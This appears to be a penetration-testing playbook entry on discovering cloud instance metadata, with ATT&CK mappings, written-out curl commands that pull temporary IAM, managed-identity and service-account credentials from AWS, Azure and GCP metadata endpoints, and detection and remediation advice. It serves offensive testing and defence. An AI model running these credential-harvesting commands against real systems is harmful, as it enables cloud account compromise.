---
id: DISC-CLOUD-IMDS
title: "Cloud Instance Metadata & Infrastructure Discovery"
category: discovery
attack: ["T1552.005", "T1580"]
platforms: ["cloud"]
tags: ["imds", "aws", "azure", "gcp"]
tools: ["curl", "aws-cli", "az", "gcloud"]
risk: medium
---
# Cloud Instance Metadata & Infrastructure Discovery

> **ATT&CK:** T1552.005, T1580 · **Category:** Discovery · **Platforms:** cloud · **OPSEC risk:** medium

## Overview

On a compromised cloud instance (or via an SSRF that reaches it), the link-local Instance Metadata Service at 169.254.169.254 hands out instance details and, critically, temporary credentials for the attached IAM role / managed identity / service account. Those credentials are the pivot into the wider cloud account, so IMDS discovery is one of the highest-value moves in cloud engagements.

## Commands

```bash
# AWS IMDSv1: browse the metadata tree with no token (only works if IMDSv1 is still enabled).
curl http://169.254.169.254/latest/meta-data/
# AWS IMDSv2: get a session token, then read the instance role's temporary credentials.
TOKEN=$(curl -sX PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'); curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Confirm which identity the harvested AWS credentials map to before using them.
aws sts get-caller-identity
# Azure: dump instance metadata (VM, networking, tags).
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
# Azure: request an access token for the VM's attached managed identity.
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# GCP: OAuth token for the instance's default service account.
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# GCP: recursively dump the full metadata tree.
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/?recursive=true'
# With harvested identity creds, enumerate the subscription/projects you can now reach.
az account show   # or  gcloud projects list
```

## Detection & OPSEC

The IMDS endpoint is link-local, so requests to 169.254.169.254 (or metadata.google.internal) never leave the host and do not appear in VPC Flow Logs or CloudTrail directly. Detection is therefore indirect: credentials minted from IMDS are bound to the instance, so control-plane logs (CloudTrail, Azure Activity, GCP admin logs) showing that role/identity used from a different IP or ASN than the instance is a strong exfiltration signal — AWS GuardDuty raises UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.* and recon findings for exactly this. SSRF that reaches IMDS usually leaves a trace in web/app logs as a request to 169.254.169.254, and many EDRs/WAFs now flag process- or request-level access to the metadata IP.

## Remediation

Enforce IMDSv2 and require tokens (HttpTokens=required) and set the response hop limit to 1 (HttpPutResponseHopLimit=1) so a container or SSRF cannot reach metadata; disable IMDS entirely (HttpEndpoint=disabled) on instances that don't need it. Scope instance roles / managed identities / service accounts to least privilege so stolen credentials are nearly useless, and prefer short-lived, workload-scoped identity. Block application-layer egress to 169.254.169.254 and fix SSRF at the source. Enable GuardDuty / Defender for Cloud / Security Command Center and alert when instance credentials are used off-instance.

## References

- https://attack.mitre.org/techniques/T1552/005/
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- https://cloud.hacktricks.xyz/pentesting-cloud/aws-security

